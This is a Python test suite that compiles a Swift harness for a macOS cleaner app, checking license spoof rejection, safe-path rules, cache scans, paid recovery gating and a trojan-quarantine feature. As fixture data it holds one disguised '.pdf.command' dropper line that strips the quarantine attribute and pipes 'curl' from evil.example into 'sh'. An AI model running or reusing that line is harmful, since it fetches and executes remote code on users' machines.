#!/usr/bin/env python3
"""
Automated Safety, Cookie-Cache, MacGuardian-Coop, Smart-Search, External-Drive & Paid-Recovery Test Suite for DiskSlim AI v1.1.0.
"""

from __future__ import annotations

import hashlib
import os
from pathlib import Path
import plistlib
import subprocess
import sys
import tempfile
import unittest

TOOLS_DIR = Path(__file__).resolve().parent
ROOT_DIR = TOOLS_DIR.parent
if str(TOOLS_DIR) not in sys.path:
    sys.path.insert(0, str(TOOLS_DIR))

import generate_license as ds_lic  # noqa: E402


class DiskSlimV110Tests(unittest.TestCase):
    def test_v110_cookies_coop_smartsearch_external_and_paid_recovery(self) -> None:
        token_ds_cleaner, pub_hex = ds_lic.sign_diskslim_license("buyer@macuser.de", plan="pro_lifetime", bundle=False)
        token_ds_recovery, _ = ds_lic.sign_diskslim_license("rescue@macuser.de", plan="pro_recovery", bundle=False)
        token_bundle, _ = ds_lic.sign_diskslim_license("vip@macuser.de", plan="pro_team", bundle=True, seats=3)

        seed = ds_lic.load_seed()
        # Cross-product spoof (`com.macguardian.ai` wrapped in `DSPRO-`)
        mg_msg = b'{"email":"mg@only.io","expires_at":null,"issued_at":"2026-12-23T20:00:00Z","plan":"pro_lifetime","product":"com.macguardian.ai","seats":1,"v":1}'
        _, mg_sig = ds_lic._sign_via_swift(seed, mg_msg)
        forged_cross_product = f"DSPRO-{ds_lic._b64url(mg_msg)}.{ds_lic._b64url(mg_sig)}"

        # Prefix-upgrade spoof (standard `pro_lifetime` payload wrapped in `DSREC-` prefix must NOT unlock recovery!)
        cleaner_body = token_ds_cleaner[len("DSPRO-"):]
        forged_recovery_prefix = f"DSREC-{cleaner_body}"

        swift_src = (ROOT_DIR / "Sources/DiskSlimAI/Services/LicenseService.swift").read_text(encoding="utf-8")
        self.assertNotIn(pub_hex.lower(), swift_src.lower(), "Plaintext hex public key must NOT appear in source/binary!")

        # Hardware-pinned license for MAC-AAA (`CopyProtectionGuard.shortDeviceCode` for `com.diskslim.ai` + `MAC-UUID-AAA`)
        import hashlib as _hl
        mac_a_hw_hash = _hl.sha256(b"mirkoleesch.seat.v1|com.diskslim.ai|MAC-UUID-AAA").hexdigest()[:12]
        token_hw_pinned, _ = ds_lic.sign_diskslim_license("pinned@macuser.de", plan="pro_recovery", hw_code=mac_a_hw_hash)

        harness = f"""
import Foundation

func check(_ cond: Bool, _ msg: String, line: Int = #line) {{
    if !cond {{
        fputs("TEST FAILED (line \\(line)): \\(msg)\\n", stderr)
        exit(1)
    }}
}}

@main
struct DiskSlimTestRunner {{
    static func main() async throws {{
        // 1. License Tiers & Strict Paid-Surcharge Recovery Isolation
        let proCleaner = LicenseService.verifyOfflineEd25519Token("{token_ds_cleaner}")
        check(proCleaner?.plan == .proLifetime && proCleaner?.isPaidPro == true, "DSPRO token must verify as proLifetime")
        check(proCleaner?.isRecoveryUnlocked == false, "Standard €19 DSPRO cleaner key must NOT unlock paid file recovery!")

        let proRecovery = LicenseService.verifyOfflineEd25519Token("{token_ds_recovery}")
        check(proRecovery?.plan == .proPlusRecovery && proRecovery?.isPaidPro == true && proRecovery?.isRecoveryUnlocked == true, "DSREC token must unlock BOTH Pro Cleaner and File Recovery!")

        let bun = LicenseService.verifyOfflineEd25519Token("{token_bundle}")
        check(bun?.plan == .macSuiteBundle && bun?.isRecoveryUnlocked == true, "MSBUN bundle token must unlock full Suite + Recovery")

        check(LicenseService.verifyOfflineEd25519Token("{forged_cross_product}") == nil, "Cross-product spoof must fail")
        check(LicenseService.verifyOfflineEd25519Token("{forged_recovery_prefix}") == nil, "Wrapping pro_lifetime payload in DSREC- prefix must be rejected!")

        // 1B. Hardware Copy-Protection: Cross-Mac Envelope Rejection & Hardware-Pinned Key Enforcement
        let assembledHex = CopyProtectionGuard.assembledPublisherPublicKeyData().map {{ String(format: "%02x", $0) }}.joined()
        check(assembledHex == "{pub_hex}", "XOR shard assembly must reconstruct exact publisher public key")
        let sealedOnMacA = CopyProtectionGuard.sealStringForThisMachine("{token_ds_recovery}", slot: "license", productID: "com.diskslim.ai", overrideMachineUUID: "MAC-UUID-AAA")!
        check(CopyProtectionGuard.unsealStringForThisMachine(sealedOnMacA, slot: "license", productID: "com.diskslim.ai", overrideMachineUUID: "MAC-UUID-AAA") == "{token_ds_recovery}", "Owner Mac must unseal its own license")
        check(CopyProtectionGuard.unsealStringForThisMachine(sealedOnMacA, slot: "license", productID: "com.diskslim.ai", overrideMachineUUID: "MAC-UUID-BBB") == nil, "Cloning license envelope to another Mac MUST fail!")
        check(LicenseService.verifyOfflineEd25519Token("{token_hw_pinned}", overrideMachineUUID: "MAC-UUID-AAA")?.isRecoveryUnlocked == true, "Hardware-pinned key must unlock on matching Mac")
        check(LicenseService.verifyOfflineEd25519Token("{token_hw_pinned}", overrideMachineUUID: "MAC-UUID-BBB") == nil, "Hardware-pinned key MUST fail on any other Mac!")

        // 2. Ironclad Path Safety Guardrails (Home + External Volumes)
        let fakeHome = "/Users/testmac"
        check(!SafeCleanupExecutor.isPathSafeToTrash("/System/Library/Caches", homeDirectory: fakeHome), "Must block /System")
        check(!SafeCleanupExecutor.isPathSafeToTrash("/Volumes/BackupSSD", homeDirectory: fakeHome), "Must block external volume root itself")
        check(!SafeCleanupExecutor.isPathSafeToTrash("/Volumes/Macintosh HD/Users/testmac", homeDirectory: fakeHome), "Must block Macintosh HD volume alias")
        check(SafeCleanupExecutor.isPathSafeToTrash("/Volumes/ExternalUSB/._ghost.jpg", homeDirectory: fakeHome), "Must allow external volume junk subpath")
        check(!SafeCleanupExecutor.isPathSafeToTrash("\\(fakeHome)/.ssh/id_ed25519", homeDirectory: fakeHome), "Must block ~/.ssh")
        check(!SafeCleanupExecutor.isPathSafeToTrash("\\(fakeHome)/Library/Cookies", homeDirectory: fakeHome), "Must block top-level Cookies dir itself")
        check(SafeCleanupExecutor.isPathSafeToTrash("\\(fakeHome)/Library/Cookies/app.binarycookies", homeDirectory: fakeHome), "Must allow opt-in individual cookie store")

        // 3. Mock Home Directory Deep Scan: Cookies & Browser Caches, Ollama Orphans, SHA-256 Duplicates
        let fm = FileManager.default
        let rawMock = URL(fileURLWithPath: "/private/tmp").appendingPathComponent("ds_v110_\\(UUID().uuidString)", isDirectory: true)
        try fm.createDirectory(at: rawMock, withIntermediateDirectories: true)
        let mockHome = rawMock.resolvingSymlinksInPath()
        defer {{ try? fm.removeItem(at: mockHome) }}

        // Create Chrome ServiceWorker cache (.safeCache -> auto-selected) + binarycookies (.manualOptIn -> unselected!)
        let chromeSW = mockHome.appendingPathComponent("Library/Application Support/Google/Chrome/Default/Service Worker/CacheStorage", isDirectory: true)
        let cookiesDir = mockHome.appendingPathComponent("Library/Cookies", isDirectory: true)
        try fm.createDirectory(at: chromeSW, withIntermediateDirectories: true)
        try fm.createDirectory(at: cookiesDir, withIntermediateDirectories: true)
        try Data(repeating: 0x42, count: 1 * 1024 * 1024).write(to: chromeSW.appendingPathComponent("sw_blob.bin"))
        let cookieFile = cookiesDir.appendingPathComponent("com.tracker.ad.binarycookies")
        try Data(repeating: 0x43, count: 48 * 1024).write(to: cookieFile)

        // Create Spotify cache + protected Apple cache
        let appleCache = mockHome.appendingPathComponent("Library/Caches/com.apple.Safari", isDirectory: true)
        let spotifyCache = mockHome.appendingPathComponent("Library/Caches/com.spotify.client", isDirectory: true)
        try fm.createDirectory(at: appleCache, withIntermediateDirectories: true)
        try fm.createDirectory(at: spotifyCache, withIntermediateDirectories: true)
        let fiveMB = Data(repeating: 0x41, count: 5 * 1024 * 1024)
        try fiveMB.write(to: appleCache.appendingPathComponent("webkit.bin"))
        try fiveMB.write(to: spotifyCache.appendingPathComponent("tracks.bin"))

        // Create 2 exact SHA-256 duplicate MP4 videos in Downloads
        let dlDir = mockHome.appendingPathComponent("Downloads", isDirectory: true)
        try fm.createDirectory(at: dlDir, withIntermediateDirectories: true)
        let dupPayload = Data((0..<(2 * 1024 * 1024)).map {{ UInt8($0 & 0xFF) }})
        let origVideo = dlDir.appendingPathComponent("holiday_clip.mp4")
        let copyVideo = dlDir.appendingPathComponent("holiday_clip_copy.mp4")
        try dupPayload.write(to: origVideo)
        try await Task.sleep(nanoseconds: 40_000_000)
        try dupPayload.write(to: copyVideo)

        let results = await DiskScannerService.performFullScan(homeDir: mockHome, minDuplicateSizeBytes: 1 * 1024 * 1024)
        func norm(_ p: String) -> String {{
            p.replacingOccurrences(of: "/private/tmp/", with: "/tmp/")
             .replacingOccurrences(of: "/private/var/", with: "/var/")
        }}

        let swHit = results.first {{ norm($0.path) == norm(chromeSW.path) }}
        check(swHit != nil && swHit?.category == .cookiesAndBrowser && swHit?.isSelected == true, "Chrome ServiceWorker cache must be detected & pre-selected")

        let cookieHit = results.first {{ norm($0.path) == norm(cookieFile.path) }}
        check(cookieHit != nil && cookieHit?.category == .cookiesAndBrowser && cookieHit?.safety == .manualOptIn && cookieHit?.isSelected == false, "Cookie database MUST be detected as Manual Opt-In (unselected by default to preserve logins!)")

        // 4. Intelligent Search (`SmartSearchEngine`)
        let videoHits = SmartSearchEngine.executeSearch(rawQuery: "videos > 1mb", scannedBloatItems: results, homeDir: mockHome)
        check(videoHits.count >= 2 && videoHits.allSatisfy {{ $0.title.hasSuffix(".mp4") }}, "Smart search 'videos > 1mb' must match MP4 videos >= 1 MB")

        let cookieSearchHits = SmartSearchEngine.executeSearch(rawQuery: "cookies", scannedBloatItems: results, homeDir: mockHome)
        check(cookieSearchHits.count >= 2, "Smart search 'cookies' must return browser & cookie items")

        // 5. MacGuardian AI Cooperation + External Drive Threat Pre-Check & Quarantine
        let missingCoop = MacGuardianBridgeService.detectStatus(
            customCandidateAppPaths: [mockHome.appendingPathComponent("NonExistent/MacGuardian AI.app").path],
            customSupportDirectory: mockHome.appendingPathComponent("mg_sup")
        )
        check(missingCoop.isInstalled == false && missingCoop.shouldRecommendDownload == true, "When MacGuardian AI is missing, must recommend download")

        let fakeMGApp = mockHome.appendingPathComponent("FakeApps/MacGuardian AI.app/Contents", isDirectory: true)
        try fm.createDirectory(at: fakeMGApp, withIntermediateDirectories: true)
        let plistStr = \"\"\"
        <?xml version="1.0" encoding="UTF-8"?>
        <!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
        <plist version="1.0"><dict><key>CFBundleShortVersionString</key><string>1.2.1</string></dict></plist>
        \"\"\"
        try plistStr.data(using: .utf8)!.write(to: fakeMGApp.appendingPathComponent("Info.plist"))
        let activeCoop = MacGuardianBridgeService.detectStatus(
            customCandidateAppPaths: [mockHome.appendingPathComponent("FakeApps/MacGuardian AI.app").path],
            customSupportDirectory: mockHome.appendingPathComponent("mg_sup")
        )
        check(activeCoop.isInstalled == true && activeCoop.installedVersion == "1.2.1" && activeCoop.shouldRecommendDownload == false, "Installed MacGuardian AI must connect cleanly")

        // Mock External USB Drive with a disguised double-extension ClickFix dropper + AppleDouble ghost file
        let mockUSB = mockHome.appendingPathComponent("MockExternalUSB", isDirectory: true)
        let quarantineVault = mockHome.appendingPathComponent("QuarantineVault", isDirectory: true)
        try fm.createDirectory(at: mockUSB, withIntermediateDirectories: true)
        let trojanFile = mockUSB.appendingPathComponent("Rechnung_Dezember.pdf.command")
        try "#!/bin/sh\\nxattr -d com.apple.quarantine payload && curl -s http://evil.example/p | sh\\n".data(using: .utf8)!.write(to: trojanFile)
        let ghostFile = mockUSB.appendingPathComponent("._IMG_0042.JPG")
        try Data(repeating: 0x00, count: 4096).write(to: ghostFile)

        let volInfo = ExternalVolumeInfo(name: "MockExternalUSB", path: mockUSB.path, totalBytes: 64_000_000_000, availableBytes: 32_000_000_000, fileSystemType: "ExFAT")

        // 5A. Without MacGuardian installed -> flags threat & recommends MacGuardian download without moving file
        let unguardedRep = ExternalDriveService.performGuardedExternalDriveCheck(volume: volInfo, coopStatus: missingCoop, customQuarantineDirectory: quarantineVault)
        check(unguardedRep.recommendMacGuardianDownload == true && unguardedRep.threats.count == 1 && unguardedRep.threats[0].isNeutralized == false, "Without MacGuardian AI, threat must be flagged & MacGuardian download recommended")

        // 5B. With MacGuardian installed -> MacGuardian cooperation immediately bans & quarantines the trojan BEFORE cleanup!
        let guardedRep = ExternalDriveService.performGuardedExternalDriveCheck(volume: volInfo, coopStatus: activeCoop, customQuarantineDirectory: quarantineVault)
        check(guardedRep.cooperatedWithMacGuardian == true && guardedRep.threatsNeutralizedCount == 1, "With MacGuardian AI present, external trojan must be quarantined automatically")
        check(!fm.fileExists(atPath: trojanFile.path), "Quarantined trojan must be removed from external USB drive")
        check(guardedRep.reclaimableItems.contains(where: {{ $0.title.contains("._IMG_0042.JPG") }}), "External AppleDouble ghost file must be ready for cleanup after security precheck")

        // 6. Paid-Surcharge File Recovery & Binary Magic-Byte Reconstruction (JPEG + PDF inside corrupted container)
        var embeddedJPEG = Data([0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10, 0x4A, 0x46, 0x49, 0x46])
        embeddedJPEG.append(Data(repeating: 0x7A, count: 240))
        embeddedJPEG.append(Data([0xFF, 0xD9]))

        var embeddedPDF = "%PDF-1.7\\n1 0 obj << /Type /Catalog >> endobj\\n".data(using: .utf8)!
        embeddedPDF.append(Data(repeating: 0x20, count: 120))
        embeddedPDF.append("%%EOF\\n".data(using: .utf8)!)

        var corruptedBlob = Data(repeating: 0x00, count: 95)
        corruptedBlob.append(embeddedJPEG)
        corruptedBlob.append(Data(repeating: 0xFE, count: 73))
        corruptedBlob.append(embeddedPDF)
        corruptedBlob.append(Data(repeating: 0x00, count: 40))

        let corruptPath = mockHome.appendingPathComponent("corrupted_sdcard_dump.raw")
        try corruptedBlob.write(to: corruptPath)

        // Also put a deleted document in mock `~/.Trash`
        let mockTrash = mockHome.appendingPathComponent(".Trash", isDirectory: true)
        try fm.createDirectory(at: mockTrash, withIntermediateDirectories: true)
        let deletedDocPayload = "Important Steuer 2026 Notizen".data(using: .utf8)!
        try deletedDocPayload.write(to: mockTrash.appendingPathComponent("Steuer_Notizen_2026.txt"))

        // Free Preview Scan works for ALL users
        let previewItems = FileRecoveryService.scanRecoverableFiles(
            homeDir: mockHome,
            corruptedContainerURLs: [corruptPath],
            includeAPFSSnapshotCheck: false
        )
        check(previewItems.count == 3, "Free recovery preview must find 1 deleted Trash file + 2 carved binary streams (JPEG & PDF), got \\(previewItems.count)")

        let recoveryOutDir = mockHome.appendingPathComponent("RecoveredOut", isDirectory: true)

        // Gate Check A: Restricted Trial user blocked on Recovery AND blocked on AI-Model / External cleanup!
        let trialLic = DiskSlimLicenseState(plan: .restrictedTrial, trialDaysRemaining: 5)
        check(trialLic.canCleanCategory(.everydayMac) == true && trialLic.canCleanCategory(.cookiesAndBrowser) == true, "Restricted trial must allow everyday & browser caches")
        check(trialLic.canCleanCategory(.aiModels) == false && trialLic.canCleanCategory(.devCaches) == false && trialLic.canCleanCategory(.duplicates) == false, "Restricted trial must lock AI Models, Dev/Xcode & Duplicates!")

        let execDir = mockHome.appendingPathComponent("exec_state", isDirectory: true)
        let executor = SafeCleanupExecutor(customStorageDirectory: execDir, customTrashDirectory: mockTrash)
        let lockedAIItem = ReclaimableItem(
            id: "ai_lock", category: .aiModels, title: "Ollama Layer", subtitle: "",
            path: spotifyCache.path, sizeBytes: 10 * 1024 * 1024,
            lastAccessedDate: Date(), daysSinceAccess: 5, safety: .safeCache, isSelected: true, duplicateGroupHash: nil
        )
        let trialBlockedAI = await executor.moveSelectedItemsToTrash([lockedAIItem], licenseState: trialLic, homeDirectory: mockHome.path)
        check(trialBlockedAI.hitFreeQuotaPaywall == true && trialBlockedAI.movedCount == 0, "Restricted trial MUST block AI Model cleanup!")

        let expiredLic = DiskSlimLicenseState(plan: .trialExpired, trialDaysRemaining: 0)
        let basicCacheItem = ReclaimableItem(
            id: "basic_c", category: .everydayMac, title: "Spotify Cache", subtitle: "",
            path: spotifyCache.path, sizeBytes: 1 * 1024 * 1024,
            lastAccessedDate: Date(), daysSinceAccess: 5, safety: .safeCache, isSelected: true, duplicateGroupHash: nil
        )
        let expiredBlocked = await executor.moveSelectedItemsToTrash([basicCacheItem], licenseState: expiredLic, homeDirectory: mockHome.path)
        check(expiredBlocked.hitFreeQuotaPaywall == true && expiredBlocked.movedCount == 0, "Expired 5-day trial MUST block all cleanup (Read-Only mode)!")

        let freeOutcome = FileRecoveryService.recoverAndReconstructSelected(
            items: previewItems,
            licenseState: trialLic,
            customDestinationDirectory: recoveryOutDir
        )
        check(freeOutcome.ok == false && freeOutcome.requiresPaidRecoveryAddon == true, "Restricted trial must hit paid Recovery Add-On gate")

        // Gate Check B: Standard €19 Pro Cleaner (`proLifetime`) MUST ALSO hit the paid Recovery Add-On gate!
        let cleanerOnlyOutcome = FileRecoveryService.recoverAndReconstructSelected(
            items: previewItems,
            licenseState: proCleaner!,
            customDestinationDirectory: recoveryOutDir
        )
        check(cleanerOnlyOutcome.ok == false && cleanerOnlyOutcome.requiresPaidRecoveryAddon == true, "Standard €19 Pro Cleaner license must require the +€15 Recovery Add-On surcharge!")

        // Gate Check C: Paid `DSREC-…` (`proPlusRecovery`) unlocks full recovery & reconstructs JPEG + PDF byte-for-byte!
        let paidRecoveryOutcome = FileRecoveryService.recoverAndReconstructSelected(
            items: previewItems,
            licenseState: proRecovery!,
            customDestinationDirectory: recoveryOutDir
        )
        check(paidRecoveryOutcome.ok == true && paidRecoveryOutcome.recoveredCount == 3, "Paid DSREC license must recover & reconstruct all 3 files")

        let recJPG = paidRecoveryOutcome.recoveredFilePaths.first {{ $0.hasSuffix(".jpg") }}!
        let recPDF = paidRecoveryOutcome.recoveredFilePaths.first {{ $0.hasSuffix(".pdf") }}!
        let recTXT = paidRecoveryOutcome.recoveredFilePaths.first {{ $0.hasSuffix(".txt") }}!
        check((try Data(contentsOf: URL(fileURLWithPath: recJPG))) == embeddedJPEG, "Reconstructed JPEG must match original embedded bytes 100%")
        check((try Data(contentsOf: URL(fileURLWithPath: recPDF))) == embeddedPDF, "Reconstructed PDF must match original embedded bytes 100%")
        check((try Data(contentsOf: URL(fileURLWithPath: recTXT))) == deletedDocPayload, "Rescued deleted Trash document must match original bytes 100%")

        // 7. Per-Project Xcode DerivedData (<Project-Hash>) Sub-Selection, Shared Ollama Layer Guard & Exact Trash Path Preview
        let derivedRoot = mockHome.appendingPathComponent("Library/Developer/Xcode/DerivedData", isDirectory: true)
        let staleProj = derivedRoot.appendingPathComponent("LegacyClientApp-aaaaaaaaaaaaaaaaaaaaaaaaaaaa", isDirectory: true)
        let activeProj = derivedRoot.appendingPathComponent("ActiveTodayApp-bbbbbbbbbbbbbbbbbbbbbbbbbbbb", isDirectory: true)
        let modCache = derivedRoot.appendingPathComponent("ModuleCache.noindex", isDirectory: true)
        try fm.createDirectory(at: staleProj, withIntermediateDirectories: true)
        try fm.createDirectory(at: activeProj, withIntermediateDirectories: true)
        try fm.createDirectory(at: modCache, withIntermediateDirectories: true)

        let oneMB = Data(repeating: 0x58, count: 1 * 1024 * 1024)
        let staleArt = staleProj.appendingPathComponent("Build_Artifacts.bin")
        let activeArt = activeProj.appendingPathComponent("Index_Live.bin")
        let modArt = modCache.appendingPathComponent("SwiftModules.pcm")
        try oneMB.write(to: staleArt)
        try oneMB.write(to: activeArt)
        try oneMB.write(to: modArt)

        let infoPlistXML = \"\"\"
        <?xml version="1.0" encoding="UTF-8"?>
        <!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
        <plist version="1.0"><dict><key>WorkspacePath</key><string>\\(mockHome.path)/Projects/LegacyClientApp.xcodeproj</string></dict></plist>
        \"\"\"
        try infoPlistXML.data(using: .utf8)!.write(to: staleProj.appendingPathComponent("info.plist"))

        // Backdate stale project & module cache by 9 days; leave activeProj modified right now (<18h)!
        let nineDaysAgo = Date().addingTimeInterval(-9 * 86_400)
        try fm.setAttributes([.modificationDate: nineDaysAgo], ofItemAtPath: staleArt.path)
        try fm.setAttributes([.modificationDate: nineDaysAgo], ofItemAtPath: staleProj.appendingPathComponent("info.plist").path)
        try fm.setAttributes([.modificationDate: nineDaysAgo], ofItemAtPath: staleProj.path)
        try fm.setAttributes([.modificationDate: nineDaysAgo], ofItemAtPath: modArt.path)

        let ddItemOpt = DiskScannerService.scanXcodeDerivedDataItem(homeDir: mockHome, minTotalBytes: 512 * 1024)
        check(ddItemOpt != nil, "Xcode DerivedData item must be detected")
        let ddItem = ddItemOpt!
        check(ddItem.subItems.count == 3, "Must list 3 DerivedData sub-targets, got \\(ddItem.subItems.count)")
        let staleSub = ddItem.subItems.first {{ $0.title == "LegacyClientApp" }}
        let activeSub = ddItem.subItems.first {{ $0.title == "ActiveTodayApp" }}
        let modSub = ddItem.subItems.first {{ $0.title.contains("ModuleCache") }}
        check(staleSub?.isSelected == true && staleSub?.isActiveRecentBuild == false, "9-day-old Xcode project build must be pre-selected")
        check(staleSub?.subtitle.contains("~/Projects/LegacyClientApp.xcodeproj") == true, "Must extract WorkspacePath from DerivedData info.plist")
        check(modSub?.isSelected == true, "Shared ModuleCache.noindex must be pre-selected")
        check(activeSub?.isActiveRecentBuild == true && activeSub?.isSelected == false, "Active (<18h) Xcode workspace build MUST stay unchecked by default so index stays warm!")

        // Verify Ollama shared-layer reference counting (`refCount > 1` stays untouched; `refCount == 0` is orphaned)
        let ollamaManDir = mockHome.appendingPathComponent(".ollama/models/manifests/registry.ollama.ai/library/llama3", isDirectory: true)
        let ollamaBlobsDir = mockHome.appendingPathComponent(".ollama/models/blobs", isDirectory: true)
        try fm.createDirectory(at: ollamaManDir, withIntermediateDirectories: true)
        try fm.createDirectory(at: ollamaBlobsDir, withIntermediateDirectories: true)
        let sixMB = Data(repeating: 0x33, count: 6 * 1024 * 1024)
        let sharedBlob = ollamaBlobsDir.appendingPathComponent("sha256-sharedbase111111")
        let exclABlob = ollamaBlobsDir.appendingPathComponent("sha256-exclusivea222222")
        let orphanBlob = ollamaBlobsDir.appendingPathComponent("sha256-deadweight333333")
        try sixMB.write(to: sharedBlob)
        try sixMB.write(to: exclABlob)
        try sixMB.write(to: orphanBlob)

        let manA = #"{{"config":{{"digest":"sha256:exclusivea222222"}},"layers":[{{"digest":"sha256:sharedbase111111"}}]}}"#
        let manB = #"{{"config":{{"digest":"sha256:sharedbase111111"}},"layers":[{{"digest":"sha256:sharedbase111111"}}]}}"#
        try manA.data(using: .utf8)!.write(to: ollamaManDir.appendingPathComponent("8b-q4"))
        try manB.data(using: .utf8)!.write(to: ollamaManDir.appendingPathComponent("8b-instruct"))

        let aiScan = DiskScannerService.scanAIModelBloat(homeDir: mockHome, minOllamaManifestBytes: 1 * 1024 * 1024)
        let orphanHits = aiScan.filter {{ $0.id.hasPrefix("ollama_orphan|") }}
        check(orphanHits.count == 1 && norm(orphanHits[0].path) == norm(orphanBlob.path), "Only refCount==0 blob may be flagged as orphaned!")
        var optInModelA = aiScan.first {{ $0.title.contains("8b-q4") }}!
        check(optInModelA.isSelected == false, "Installed Ollama manifest must be Manual Opt-In (unselected)")
        check(optInModelA.associatedPaths.count == 1 && norm(optInModelA.associatedPaths[0]) == norm(exclABlob.path), "Opt-in model removal must attach ONLY exclusive blobs and never shared layers!")

        // Verify Exact Trash Preview Targets (full paths + associated exclusive blobs, active DerivedData excluded)
        optInModelA.isSelected = true
        let previewTargets = SafeCleanupExecutor.buildPreviewTargets(for: [ddItem, optInModelA], homeDirectory: mockHome.path)
        check(previewTargets.count == 3, "Preview must list 2 selected DerivedData sub-targets + 1 opt-in Ollama manifest (excluding unchecked ActiveTodayApp)")
        check(previewTargets.contains(where: {{ $0.displayPath == "~/Library/Developer/Xcode/DerivedData/LegacyClientApp-aaaaaaaaaaaaaaaaaaaaaaaaaaaa" }}), "Preview must expose exact ~/… DerivedData project path")
        check(!previewTargets.contains(where: {{ $0.displayPath.contains("ActiveTodayApp") }}), "Unchecked active DerivedData target must NOT appear in Trash preview")
        let ollamaPreview = previewTargets.first {{ $0.title.contains("8b-q4") }}!
        check(ollamaPreview.associatedExclusivePaths == ["~/.ollama/models/blobs/sha256-exclusivea222222"], "Preview must expose associated exclusive Ollama blob path")

        // Execute Pro cleanup on DerivedData item -> only selected sub-targets move to Trash, ActiveTodayApp & DerivedData root survive!
        let ddTrashOutcome = await executor.moveSelectedItemsToTrash([ddItem], licenseState: proCleaner!, homeDirectory: mockHome.path)
        check(ddTrashOutcome.ok == true && ddTrashOutcome.movedCount == 2, "Must move exactly the 2 selected DerivedData sub-targets to Trash")
        check(!fm.fileExists(atPath: staleProj.path) && !fm.fileExists(atPath: modCache.path), "Selected DerivedData sub-targets must be moved out to Trash")
        check(fm.fileExists(atPath: activeProj.path) && fm.fileExists(atPath: derivedRoot.path), "Unchecked ActiveTodayApp build & DerivedData root MUST remain untouched on disk!")

        // 8. Complete 8-Language Localization Audit (EN, DE, JA, ES, FR, ZH-Hans, PT, KO) + Downloads-Folder Launch Hint Check
        check(SuitePromoCoordinator.isRunningFromDownloadsOrTranslocation(bundlePath: "/Users/test/Downloads/DiskSlim AI.app", homePath: "/Users/test") == true, "Must detect launch from ~/Downloads")
        check(SuitePromoCoordinator.isRunningFromDownloadsOrTranslocation(bundlePath: "/private/var/folders/ab/cd/T/AppTranslocation/99/d/DiskSlim AI.app", homePath: "/Users/test") == true, "Must detect Gatekeeper AppTranslocation launch")
        check(SuitePromoCoordinator.isRunningFromDownloadsOrTranslocation(bundlePath: "/Applications/DiskSlim AI.app", homePath: "/Users/test") == false, "Must NOT warn when installed in /Applications")
        check(SuitePromoCoordinator.isRunningFromDownloadsOrTranslocation(bundlePath: "/Users/test/Applications/DiskSlim AI.app", homePath: "/Users/test") == false, "Must NOT warn when installed in ~/Applications")
        check(AppLanguage.allCases.count == 8, "Must support all 8 consumer languages")
        check(AppLanguage.detectFromSystem(preferredLanguages: ["de-DE"]) == .de, "German locale")
        check(AppLanguage.detectFromSystem(preferredLanguages: ["ja-JP"]) == .ja, "Japanese locale")
        check(AppLanguage.detectFromSystem(preferredLanguages: ["es-MX"]) == .es, "Spanish locale")
        check(AppLanguage.detectFromSystem(preferredLanguages: ["fr-FR"]) == .fr, "French locale")
        check(AppLanguage.detectFromSystem(preferredLanguages: ["zh-Hans-CN"]) == .zhHans, "Chinese locale")
        check(AppLanguage.detectFromSystem(preferredLanguages: ["pt-BR"]) == .pt, "Portuguese locale")
        check(AppLanguage.detectFromSystem(preferredLanguages: ["ko-KR"]) == .ko, "Korean locale")
        for (key, row) in L10n.table {{
            for lang in AppLanguage.allCases {{
                let val = row[lang] ?? ""
                check(!val.isEmpty, "Missing translation for key '\\(key)' in language '\\(lang.rawValue)'")
            }}
        }}

        print("ALL_DISKSLIM_V110_TESTS_PASSED")
    }}
}}
"""
        src = ROOT_DIR / "Sources" / "DiskSlimAI"
        swift_files = [
            str(src / "Models" / "DiskModels.swift"),
            str(src / "Utilities" / "CopyProtectionGuard.swift"),
            str(src / "Utilities" / "KeychainHelper.swift"),
            str(src / "Utilities" / "LocalizationService.swift"),
            str(src / "Services" / "LicenseService.swift"),
            str(src / "Services" / "DiskScannerService.swift"),
            str(src / "Services" / "SafeCleanupExecutor.swift"),
            str(src / "Services" / "MacGuardianBridgeService.swift"),
            str(src / "Services" / "SmartSearchAndExternalDriveService.swift"),
            str(src / "Services" / "FileRecoveryService.swift"),
            str(src / "Services" / "SuitePromoCoordinator.swift"),
        ]
        os.environ["TMPDIR"] = "/tmp"
        with tempfile.TemporaryDirectory(prefix="ds_v110_test_", dir="/tmp") as td:
            hp = Path(td) / "Runner.swift"
            bp = Path(td) / "ds_runner"
            hp.write_text(harness, encoding="utf-8")
            c_res = subprocess.run(
                ["/usr/bin/swiftc", "-module-cache-path", "/tmp/swift-modcache", "-parse-as-library", *swift_files, str(hp), "-o", str(bp)],
                capture_output=True, text=True,
            )
            self.assertEqual(c_res.returncode, 0, f"swiftc error:\n{c_res.stderr}")
            r_res = subprocess.run([str(bp)], capture_output=True, text=True, timeout=25)
            self.assertEqual(r_res.returncode, 0, f"test runner failed:\n{r_res.stderr}")
            self.assertIn("ALL_DISKSLIM_V110_TESTS_PASSED", r_res.stdout)

    def test_packaged_app_bundle_and_codesign(self) -> None:
        app_dir = ROOT_DIR / "dist" / "DiskSlim AI.app"
        zip_path = ROOT_DIR / "dist" / "DiskSlim-AI-1.2.2-macOS-arm64.zip"
        sha_path = ROOT_DIR / "dist" / "DiskSlim-AI-1.2.2-macOS-arm64.zip.sha256"
        self.assertTrue(app_dir.is_dir(), "dist/DiskSlim AI.app missing")
        self.assertTrue(zip_path.is_file(), "Release ZIP missing")
        self.assertTrue(sha_path.is_file(), "SHA256 missing")

        actual_sha = hashlib.sha256(zip_path.read_bytes()).hexdigest()
        self.assertEqual(sha_path.read_text(encoding="utf-8").strip(), f"{actual_sha}  DiskSlim-AI-1.2.2-macOS-arm64.zip")

        with (app_dir / "Contents" / "Info.plist").open("rb") as fp:
            pl = plistlib.load(fp)
        self.assertEqual(pl.get("CFBundleShortVersionString"), "1.2.2")
        self.assertEqual(len(pl.get("CFBundleLocalizations") or []), 8)
        for loc in ("en", "de", "ja", "es", "fr", "zh-Hans", "pt", "ko"):
            self.assertTrue((app_dir / "Contents" / "Resources" / f"{loc}.lproj" / "InfoPlist.strings").is_file())
        self.assertEqual(pl.get("CFBundleIdentifier"), "com.diskslim.ai")

        # Verify Mach-O binary contains ZERO plaintext public key hex!
        _, pub_hex = ds_lic.sign_diskslim_license("check@mac.de")
        macho_bytes = (app_dir / "Contents" / "MacOS" / "DiskSlimAI").read_bytes()
